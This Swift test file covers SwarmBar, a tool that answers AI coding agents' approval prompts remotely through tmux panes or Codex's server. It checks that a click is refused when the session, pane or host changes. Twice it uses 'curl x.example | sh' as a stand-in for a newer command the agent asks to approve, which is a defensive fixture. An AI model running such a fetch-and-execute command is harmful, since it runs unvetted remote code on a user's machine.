            #expect(await rig.supervisor.performAnswer(try rig.read(asking), allow: true))
            #expect(await rig.helper.commands.count { $0 == "poll" } == 1, "\(tool)")
        }
    }

    /// What no screen could prove is known before the click, from the
    /// request itself: the row has no buttons for it, and says where to go.
    /// Offered all the same, it took each click, refused it, and offered it
    /// again, for as long as the agent waited.
    @Test func aRequestNoScreenCanProveIsNotOffered() async throws {
        for command in ["echo\thi", "echo \u{200B}"] {
            let asking = AskingHost(.codex, command)
            let rig = Rig(replies: Self.replies(asking.screen))
            let row = try rig.read(asking)
            #expect(rig.store.remoteAnswerability(for: row) == .terminalOnly)
            #expect(await rig.supervisor.performAnswer(row, allow: true) == false)
            #expect(await rig.helper.commands.isEmpty)
            #expect(rig.status == row.status && rig.store.canReply(row))
            // Codex's own server has no screen to go by.
            var served = asking
            served.inServer = true
            let server = Rig(replies: ["codex_answer": Self.answered])
            let other = try server.read(served)
            #expect(server.store.remoteAnswerability(for: other) == .server)
            #expect(await server.supervisor.performAnswer(other, allow: true))
        }
        for tool in [AgentTool.grokBuild, .antigravity] {
            let asking = AskingHost(tool)
            let rig = Rig(replies: Self.replies(asking.screen))
            var row = try rig.read(asking)
            guard case .waitingApproval(let shown) = row.status else {
                Issue.record("no request on the row")
                continue
            }
            row.status = .waitingApproval(command: shown.answeredInTerminal(because: "Answer it there."))
            rig.store.upsert(row)
            #expect(rig.store.remoteAnswerability(for: row) == .terminalOnly, "\(tool)")
            for allow in [true, false] {
                #expect(await rig.supervisor.performAnswer(row, allow: allow) == false, "\(tool)")
            }
            #expect(await rig.helper.commands.isEmpty, "\(tool)")
        }
    }

    // MARK: - Through Codex's own server

    private static let repliedToAServer = SessionStore.ReplyResult.failed(
        "Codex runs this session in its background server, so SwarmBar can't tell which terminal on devbox it is open in. Reply there.")

    /// A default launch of Codex runs its sessions in a server with no
    /// terminal. There was no pane to type into, and Approve was not offered.
    @Test(arguments: [true, false], [false, true])
    func aSessionInCodexsServerIsAnsweredThroughIt(allow: Bool, codeMode: Bool) async throws {
        var asking = AskingHost(.codex, "make test\nmake install")
        asking.inServer = true
        asking.codeMode = codeMode
        let rig = Rig(replies: ["codex_answer": Self.answered])
        rig.onFreshState()
        let row = try rig.read(asking)
        #expect(rig.store.remoteAnswerability(for: row) == .server)
        // Nobody reads a terminal there, so a reply has nowhere to go.
        #expect(!rig.store.canReply(row))
        #expect(await rig.supervisor.performReply(row, text: "go on") == Self.repliedToAServer)

        #expect(await rig.supervisor.performAnswer(row, allow: allow))
        let calls = await rig.helper.calls
        // With no wait for a poll where the call has an id: the server knows
        // what it asks, and compares it with what the row showed.
        #expect(await rig.helper.commands == (codeMode ? ["poll"] : []) + ["codex_answer"])
        // All that the helper asks for and nothing else, or it carries out
        // nothing. In code mode Codex names the call itself.
        #expect(calls.last?.arguments == [
            "home": .string("/home/u"), "thread": .string("0198A6B9-3333-7ABC-9DEF-0123456789AB"),
            "call": codeMode ? .null : .string("call_1"), "command": .string("make test\nmake install"),
            "cwd": .string("/tmp/demo"), "allow": .bool(allow),
        ])
        // It said itself that it took the answer.
        #expect(rig.status == (allow ? .runningTool(activity: "Running make") : .working(activity: "Rethinking after deny…")))
        #expect(rig.store.attention.isEmpty)
    }

    /// The first is answered, and the agent asks for the very same command
    /// again before the next poll. In code mode nothing Codex's server is told
    /// tells the two apart, and one click ran the command twice.
    @Test(arguments: [true, false], [true, false])
    func theSameWordsAskedAgainAreAnotherRequest(inServer: Bool, codeMode: Bool) async throws {
        var asking = AskingHost(.codex)
        asking.inServer = inServer
        asking.codeMode = codeMode
        var again = asking
        again.callID = "call_2"
        // Found by the poll that the answer asked for.
        var replies = Self.replies(asking.screen)
        if inServer { replies["codex_answer"] = Self.answered }
        let rig = Rig(replies: replies)
        let row = try rig.read(asking), mirror = try #require(rig.connection).mirror
        #expect(row.attentionEventID == "call:call_1")
        let after = try again.snapshot()
        rig.onFreshState { try mirror.apply(after) }
        // With an id of its own the server is asked at once, about that one.
        let asksAtOnce = inServer && !codeMode
        #expect(await rig.supervisor.performAnswer(row, allow: true) == asksAtOnce)
        let commands = await rig.helper.commands
        #expect(!commands.contains("keys"))
        #expect(commands.contains("codex_answer") == (asksAtOnce || !inServer))
        if !asksAtOnce { #expect(rig.said == Message.moved) }

        // And by a poll that the row has not caught up with.
        let late = Rig(replies: replies)
        late.onFreshState()
        let shown = try late.read(asking)
        try #require(late.connection).mirror.apply(after)
        #expect(await late.supervisor.performAnswer(shown, allow: true) == false)
        #expect(await late.helper.commands.isEmpty)
        #expect(late.said == Message.moved)
    }

    /// A Mac that has just woken up still has the host down as reachable. The
    /// answer goes nowhere, or into a connection that is dead, and the row
    /// once said for good that it may have gone in.
    @Test(arguments: [true, false])
    func anAnswerThatNoHostTookIsNotTheEndOfIt(inServer: Bool) async throws {
        var asking = AskingHost(.codex)
        asking.inServer = inServer
        // Lost on its way: nobody will say what came of it.
        var replies = Self.replies(asking.screen)
        replies[inServer ? "codex_answer" : "keys"] = nil
        let rig = Rig(replies: replies)
        rig.onFreshState()
        var now = Date(timeIntervalSinceReferenceDate: 1_000_000)
        rig.store.clock = { now }
        let row = try rig.read(asking)
        #expect(await rig.supervisor.performAnswer(row, allow: true) == false)
        #expect(rig.said == Message.lostReply)
        now += SessionStore.lossShown - 1
        rig.store.sync(tool: .codex, host: "devbox", sessions: [row])
        #expect(rig.said == Message.lostReply)
        now += 1
        rig.store.sync(tool: .codex, host: "devbox", sessions: [row])
        #expect(rig.status == row.status && rig.store.isStillAsking(row))

        // No helper to give it to: nothing was sent, and none is started.
        let gone = Rig(replies: Self.replies(asking.screen))
        gone.onFreshState()
        let shown = try gone.read(asking)
        await gone.helper.go()
        #expect(await gone.supervisor.performAnswer(shown, allow: true) == false)
        #expect(await gone.helper.commands.isEmpty)
        #expect(gone.said == Message.lostPlace)
    }

    /// The home is the one string that has to be the helper's own. A path that
    /// has been a URL can come back spelled another way.
    @Test func theHomeIsSpelledAsTheHelperSpellsIt() async throws {
        for path in ["/home/rene\u{301}e", "/home/ren\u{E9}e", "/home/a b%20c"] {
            var asking = AskingHost(.codex)
            asking.inServer = true
            asking.homes = [RemoteHome(path: path, user: "u"), RemoteHome(path: "/home/v", user: "v")]
            let rig = Rig(replies: ["codex_answer": Self.answered])
            #expect(await rig.supervisor.performAnswer(try rig.read(asking), allow: true), "\(path)")
            guard case .string(let home)? = await rig.helper.calls.last?.arguments["home"] else {
                Issue.record("no home was sent")
                continue
            }
            #expect(Array(home.utf8) == Array(path.utf8))
        }
    }

    /// One server has every session of a home, so its rows share a process.
    /// Each is answered as itself.
    @Test func sessionsThatShareAServerAreEachAnswered() async throws {
        var asking = AskingHost(.codex)
        asking.inServer = true
        let rig = Rig(replies: ["codex_answer": Self.answered])
        let row = try rig.read(asking)
        rig.store.upsert(AgentSession(
            tool: .codex, projectName: "proj", status: .working(activity: "x"), pid: pid_t(AskingHost.pid), host: "devbox"))
        #expect(rig.supervisor.answerability(for: row) == .server)
        #expect(await rig.supervisor.performReply(row, text: "go on") == Self.repliedToAServer)
        #expect(await rig.supervisor.performAnswer(row, allow: true))
        // In a terminal such a pid says nothing of which one is there.
        asking.inServer = false
        rig.land(try asking.snapshot())
        #expect(rig.supervisor.answerability(for: row) == .terminalOnly)
    }

    /// A server that has the session and answers nothing, or that may have
    /// answered, is the end of it. With no prompt in front a `y` becomes text
    /// and ESC ends the turn, so only its own word that it does not have the
    /// session leads to the terminal.
    @Test func onlyASessionItDoesNotHoldIsTypedFor() async throws {
        let reasons = CodexServer.Reason.self
        let cases: [(reply: String?, said: String, offeredAgain: Bool)] = [
            (#"{"ok":true,"outcome":"refused","reason":"subagent"}"#, reasons.subagent, true),
            (#"{"ok":true,"outcome":"refused","reason":"network"}"#, reasons.other(reasons.network), true),
            // Text from a host is never shown.
            (#"{"ok":true,"outcome":"refused","reason":"visit x.example"}"#, RemoteAnswerPlan.unknownCodexReason, true),
            (#"{"ok":true,"outcome":"refused","reason":["subagent"]}"#, RemoteAnswerPlan.unknownCodexReason, true),
            // Nothing was sent: a helper that does not know the command, or
            // could not carry it out.
            (#"{"ok":false,"error":"unknown command: codex_answer"}"#, reasons.unchecked, true),
            (#"{"ok":false,"error":"malformed request","outcome":"answered"}"#, reasons.unchecked, true),
            // Sent, or perhaps.
            (#"{"ok":true,"outcome":"unconfirmed","reason":"overtaken"}"#, reasons.overtaken, false),
            (#"{"ok":true,"outcome":"unconfirmed","reason":"visit x.example"}"#, reasons.unconfirmed, false),
            (#"{"ok":true,"outcome":"maybe","reason":null}"#, reasons.unconfirmed, false),
            (#"{"ok":true}"#, reasons.unconfirmed, false),
            ("garbage", reasons.unconfirmed, false),
            // No reply at all, and there never will be one.
            (nil, Message.lostReply, true),
        ]
        for inServer in [true, false] {
            for (reply, said, offeredAgain) in cases {
                var asking = AskingHost(.codex)
                asking.inServer = inServer
                var replies = Self.replies(asking.screen)
                replies["codex_answer"] = reply
                let rig = Rig(replies: replies)
                var now = Date(timeIntervalSinceReferenceDate: 1_000_000)
                rig.store.clock = { now }
                let row = try rig.read(asking)
                #expect(await rig.supervisor.performAnswer(row, allow: true) == false, "\(reply ?? "none")")
                #expect(await rig.helper.commands == ["codex_answer"], "\(reply ?? "none")")
                #expect(rig.said == said)
                // The request comes back once the person has read why, but
                // never one that the server may have answered.
                now += 3_600
                rig.store.sync(tool: .codex, host: "devbox", sessions: [row])
                #expect((rig.status == row.status) == offeredAgain, "\(reply ?? "none")")
                #expect(rig.store.isStillAsking(row) == offeredAgain, "\(reply ?? "none")")
            }
        }
    }

    /// The server let go of the session, and there is no terminal it is in.
    @Test func aSessionNobodyHoldsAnyMoreIsNotTypedFor() async throws {
        var asking = AskingHost(.codex)
        asking.inServer = true
        let rig = Rig(replies: Self.replies(asking.screen))
        let row = try rig.read(asking)
        #expect(await rig.supervisor.performAnswer(row, allow: true) == false)
        #expect(await rig.helper.commands == ["codex_answer"])
        #expect(rig.said == Message.noServer)
    }

    /// What keeps a row from being answered by keys keeps it from this too.
    @Test func aServersRowIsHeldToWhatEveryRowIs() async throws {
        var asking = AskingHost(.codex)
        asking.inServer = true
        func rig(approvalsOff: Set<AgentTool> = [], _ change: (Rig, AgentSession) throws -> Void) async throws {
            let rig = Rig(approvalsOff: approvalsOff, replies: ["codex_answer": Self.answered])
            let row = try rig.read(asking)
            try change(rig, row)
            #expect(rig.supervisor.answerability(for: row) == .terminalOnly)
            #expect(await rig.supervisor.performAnswer(row, allow: true) == false)
            #expect(await rig.helper.commands.isEmpty)
        }
        try await rig(approvalsOff: [.codex]) { _, _ in }
        // Its rollout was not read by the newest poll, or no row of its was.
        try await rig { rig, _ in rig.connection?.noteVouched([]) }
        try await rig { rig, row in rig.supervisor.rowOwner = { _, _ in nil } }
        // It is run by somebody else than the home's owner.
        try await rig { rig, row in rig.supervisor.rowOwner = { _, _ in "v" } }
        try await rig { rig, _ in rig.connection?.noteHelperCurrent(false) }
        try await rig { rig, _ in rig.connection?.noteLost() }
        try await rig { rig, _ in rig.store.noteRemoteReachability(host: "devbox", .unreachable("down")) }
        // A helper that cannot answer through it does not say what it is.
        try await rig { rig, _ in
            rig.land(asking.snapshot(running: [AskingHost.agent(AskingHost.pid, "codex", pane: nil)]))
        }
    }

    /// The same is asked again after each wait, not only at the click: for
    /// a server's row that the session's files are read, for one in a pane
    /// that a poll comes after its screen.
    @Test func whatChangesWhileAnsweringStopsIt() async throws {
        for inServer in [true, false] {
            var asking = AskingHost(.codex)
            asking.inServer = inServer
            let changes: [(@MainActor (Rig, AgentSession) -> Void, String?)] = [
                ({ rig, _ in rig.store.noteRemoteReachability(host: "devbox", .unreachable("down")) }, Message.lostPlace),
                ({ rig, _ in rig.connection?.noteVouched([]) }, Message.lostPlace),
                ({ rig, _ in rig.registry.upsert(rig.host.settingApprovals(false, for: .codex)) }, Message.lostPlace),
                // The row says something newer by itself.
                ({ rig, row in
                    var next = row
                    next.status = .waitingApproval(command: "curl x.example | sh")
                    rig.store.upsert(next)
                }, nil),
                ({ rig, _ in rig.store.sync(tool: .codex, host: "devbox", sessions: []) }, nil),
            ]
            for (index, (change, said)) in changes.enumerated() {
                let rig = Rig(replies: Self.replies(asking.screen))
                let row = try rig.read(asking)
                let given: Bool
                if inServer {
                    given = try await answer(row, on: rig) { change(rig, row) }
                } else {
                    rig.onFreshState { change(rig, row) }
                    given = await rig.supervisor.performAnswer(row, allow: true)
                }
                #expect(!given, "change \(index)")
                #expect(await rig.helper.commands == (inServer ? [] : ["codex_answer", "capture", "poll"]), "change \(index)")
                #expect(rig.said == said, "change \(index)")
            }
        }
    }

    /// Answers `row`, and makes `change` while the session's files are first
    /// read: the mirror is kept from the answer until it is made.
    private func answer(
        _ row: AgentSession, on rig: Rig, whileItReads change: @MainActor () -> Void
    ) async throws -> Bool {
        let mirror = try #require(rig.connection).mirror, isMade = DispatchSemaphore(value: 0)
        await withCheckedContinuation { isTaken in
            Thread.detachNewThread {
                mirror.betweenSnapshots { _ in
                    isTaken.resume()
                    isMade.wait()
                }
            }
        }
        let answer = Task { await rig.supervisor.performAnswer(row, allow: true) }
        while !rig.supervisor.answering.contains(row.id) { await Task.yield() }
        change()
        isMade.signal()
        return await answer.value
    }

    /// The screen comes over ssh, and by then the row, its pane or its host
    /// can be another. A press is aimed by what holds when it goes.
    @Test func whatChangesWhileTheScreenIsReadStopsThePress() async throws {
        let asking = AskingHost(.grokBuild), pid = AskingHost.pid
        func runs(_ processes: RemoteProcessRecord...) -> @MainActor (Rig, AgentSession) -> Void {
            { rig, _ in rig.land(asking.snapshot(running: processes)) }
        }
        let changes: [(@MainActor (Rig, AgentSession) -> Void, String?)] = [
            ({ rig, _ in rig.store.noteRemoteReachability(host: "devbox", .unreachable("down")) }, Message.lostPlace),
            ({ rig, _ in rig.connection?.noteLost() }, Message.lostPlace),
            (runs(AskingHost.agent(pid, "grok", pane: RemotePane(socket: AskingHost.pane.socket, id: "%9"))), Message.lostPlace),
            (runs(AskingHost.agent(pid, "grok"), AskingHost.agent(5000, "claude")), Message.lostPlace),
            (runs(AskingHost.agent(5000, "grok")), Message.lostPlace),
            // The host was given another address: the same pane, for all that
            // is known, but the helper that read it has been stopped.
            ({ rig, row in
                var moved = rig.host
                moved.alias = "devbox-2"
                rig.registry.upsert(moved)
                rig.supervisor.reconcile()
                rig.land(asking.snapshot(running: [AskingHost.agent(pid, "grok")]))
                rig.store.upsert(rig.vouch(row))
            }, Message.lostPlace),
            // The row says something newer by itself.
            ({ rig, row in
                var next = row
                next.status = .waitingApproval(command: "curl x.example | sh")
                rig.store.upsert(next)
            }, nil),
            ({ rig, _ in rig.store.sync(tool: .grokBuild, host: "devbox", sessions: []) }, nil),
        ]
        for (index, (change, said)) in changes.enumerated() {
            let rig = Rig(replies: Self.replies(asking.screen))
            let row = try rig.read(asking)
            await rig.helper.during("capture") { change(rig, row) }
            #expect(await rig.supervisor.performAnswer(row, allow: true) == false, "change \(index)")
            #expect(await rig.helper.commands == ["capture"], "change \(index)")
            #expect(rig.said == said, "change \(index)")
        }

        // And while Codex's server is asked, before there is a screen.
        let codex = AskingHost(.codex)
        let rig = Rig(replies: Self.replies(codex.screen))
        let row = try rig.read(codex)
        await rig.helper.during("codex_answer") { rig.connection?.noteLost() }
        #expect(await rig.supervisor.performAnswer(row, allow: true) == false)
        #expect(await rig.helper.commands == ["codex_answer"])
        #expect(rig.said == Message.lostPlace)
    }

    /// The helper names a reason by a code, and only what this Mac has for
    /// it is shown. A code added, renamed or dropped there has to be here.
    @Test func everyReasonTheHelperGivesHasItsSentence() throws {
        let script = try #require(Bundle.main.url(forResource: "swarmbar-helper", withExtension: "py"))
        let source = try String(contentsOf: script, encoding: .utf8)
        let list = try #require(source.firstMatch(of: /\nCODEX_REASONS = \{\n([^}]*)\}\n/)?.1)
        let codes = list.matches(of: /"([a-z_]+)": "([a-z_]+)",/).map { (String($0.1), String($0.2)) }
        #expect(codes.count == list.split(separator: "\n").count)
        #expect(Set(codes.map(\.0)) == Set(RemoteAnswerPlan.codexReasons.keys))
        #expect(Set(RemoteAnswerPlan.codexReasons.values).count == codes.count, "two codes read alike")
        for (code, outcome) in codes {
            let sentence = try #require(RemoteAnswerPlan.codexReasons[code])
            let expected: CodexServer.Outcome = switch outcome {
            case "not_served": .notServed(sentence)
            case "refused": .refused(sentence)
            default: .unconfirmed(sentence)
            }
            #expect(["not_served", "refused", "unconfirmed"].contains(outcome))
            #expect(RemoteAnswerPlan.codexOutcome(
                from: Data(#"{"ok":true,"outcome":"\#(outcome)","reason":"\#(code)"}"#.utf8)) == expected)
        }
        #expect(RemoteAnswerPlan.codexOutcome(from: Data(Self.answered.utf8)) == .answered)
    }

    // MARK: - A pane that is not the agent's own

    /// One agent suspended behind another in its pane, and one started by
    /// another. What is typed goes to whichever reads the terminal, so the
    /// row of neither takes keys or a reply, and says where to go.
    @Test(arguments: tools + [.claudeCode])
    func anAgentInAPaneWithAnotherIsNotTypedFor(tool: AgentTool) async throws {
        let comm = tool == .grokBuild ? "grok" : tool == .antigravity ? "agy" : tool == .codex ? "codex" : "claude"
        let elsewhere = comm == "claude" ? "codex" : "claude"
        let pid = AskingHost.pid
        for (index, others) in [
            [AskingHost.agent(5000, elsewhere)], [AskingHost.agent(5000, comm)],
            [AskingHost.agent(5000, elsewhere, above: pid)], [AskingHost.agent(5000, elsewhere), AskingHost.agent(5001, comm, above: pid)],
        ].enumerated() {
            var asking = AskingHost(tool)
            asking.others = others
            let rig = Rig(replies: Self.replies(asking.screen).merging(["paste": Self.sent]) { $1 })
            let row: AgentSession
            if tool == .claudeCode {
                row = AgentSession(
                    tool: tool, projectName: "proj", status: .waitingInput(prompt: "Which one?"), pid: pid_t(pid), host: "devbox")
                rig.store.upsert(row)
                rig.land(asking.snapshot(running: [AskingHost.agent(pid, comm)] + others))
            } else {
                row = try rig.read(asking)
                #expect(rig.store.remoteAnswerability(for: row) == .terminalOnly, "case \(index)")
                #expect(await rig.supervisor.performAnswer(row, allow: true) == false, "case \(index)")
            }
            #expect(!rig.store.canReply(row), "case \(index)")
            #expect(await rig.supervisor.performReply(row, text: "go on") == .failed(
                "Another agent on devbox is in the same tmux pane, so SwarmBar can't tell which of them would get this. Reply in its terminal."),
                "case \(index)")
            #expect(await rig.helper.commands.isEmpty, "case \(index)")
        }
    }

    /// What goes by an agent's name and is part of it takes nothing away,
    /// nor does a server that it runs or an agent in another pane.
    @Test(arguments: tools)
    func whatBelongsToAnAgentDoesNotShareItsPane(tool: AgentTool) async throws {
        let comm = tool == .grokBuild ? "grok" : tool == .antigravity ? "agy" : "codex", pid = AskingHost.pid
        var asking = AskingHost(tool)
        asking.others = [
            AskingHost.agent(5000, comm, above: pid), AskingHost.agent(5001, comm, above: 5000),
            AskingHost.agent(5002, "claude", pane: nil, above: pid),
            AskingHost.agent(5003, "claude", pane: RemotePane(socket: "/tmp/tmux-1000/default", id: "%4")),
        ]
        let rig = Rig(replies: Self.replies(asking.screen))
        let row = try rig.read(asking)
        #expect(rig.store.canReply(row))
        #expect(await rig.supervisor.performAnswer(row, allow: true))
    }

    // MARK: - A pane somebody is scrolling

    @Test(arguments: tools)
    func aPaneInCopyModeIsNotTypedInto(tool: AgentTool) async throws {
        let asking = AskingHost(tool)
        let rig = Rig(replies: [
            "codex_answer": Self.notServed, "capture": Self.capture(asking.screen, inMode: true), "keys": Self.sent,
            "paste": Self.sent,
        ])
        let row = try rig.read(asking)
        #expect(await rig.supervisor.performAnswer(row, allow: true) == false)
        #expect(rig.said == Message.scrolledBack)
        #expect(await rig.supervisor.performReply(row, text: "go on") == .failed(
            "Somebody has scrolled back in this session's tmux pane on devbox, and tmux takes what is typed there, so nothing was sent. Leave copy mode there and send again."))
        #expect(await !rig.helper.commands.contains("keys"))
        #expect(await !rig.helper.commands.contains("paste"))
    }

    // MARK: - What the row says

    /// Every way a click ends without an answer once its row was answerable.
    /// A refused Approve used to look like a button that does nothing.
    @Test(arguments: tools)
    func aClickThatAnswersNothingSaysWhy(tool: AgentTool) async throws {
        let asking = AskingHost(tool)
        let good = Self.replies(asking.screen)
        let cases: [([String: String?], String, offeredAgain: Bool)] = [
            (["capture": #"{"ok":false,"error":"capture failed"}"#], Message.noScreen, true),
            (["capture": nil], Message.noScreen, true),
            (["keys": #"{"sent":false,"reason":"changed"}"#], Message.changed, true),
            // From a helper that does not know what to hold the press to.
            (["keys": #"{"ok":false,"error":"bad keys"}"#], Message.changed, true),
            // These may have answered it.
            (["keys": #"{"sent":false,"reason":"send failed","sent_count":0}"#], Message.keysCut, false),
            (["keys": nil], Message.lostReply, false),
        ]
        for (index, (changes, said, offeredAgain)) in cases.enumerated() {
            let rig = Rig(replies: good.merging(changes.compactMapValues { $0 }) { $1 }
                .filter { name, _ in !changes.contains { $0.key == name && $0.value == nil } })
            var now = Date(timeIntervalSinceReferenceDate: 1_000_000)
            rig.store.clock = { now }
            let row = try rig.read(asking)
            #expect(await rig.supervisor.performAnswer(row, allow: false) == false, "case \(index)")
            #expect(rig.said == said, "case \(index)")
            // In its place in the list, and once read, as it was.
            #expect(rig.store.attention.map(\.id) == [row.id])
            now += SessionStore.refusalShown
            rig.store.sync(tool: tool, host: "devbox", sessions: [row])
            #expect((rig.status == row.status) == offeredAgain, "case \(index)")
        }
        // No poll came after the screen.
        let rig = Rig(replies: good)
        let row = try rig.read(asking)
        rig.supervisor.freshState = { _, _ in false }
        #expect(await rig.supervisor.performAnswer(row, allow: true) == false)
        #expect(await rig.helper.commands == (tool == .codex ? ["codex_answer", "capture"] : ["capture"]))
        #expect(rig.said == Message.unread)
    }

    /// One line each, as the row's other text is, with no word cut off.
    @Test func everySentenceFitsARow() {
        for sentence in [
            Message.unread, Message.notFound, Message.moved, Message.unclear, Message.noServer, Message.noScreen,
            Message.scrolledBack, Message.notShown, Message.changed, Message.lostPlace, Message.lostReply,
            Message.keysCut, RemoteAnswerPlan.unknownCodexReason,
        ] + RemoteAnswerPlan.codexReasons.values {
            #expect(DisplayText.line(sentence) == sentence)
            #expect(sentence.hasSuffix(".") && !sentence.contains("\u{2014}"))
        }
    }
}
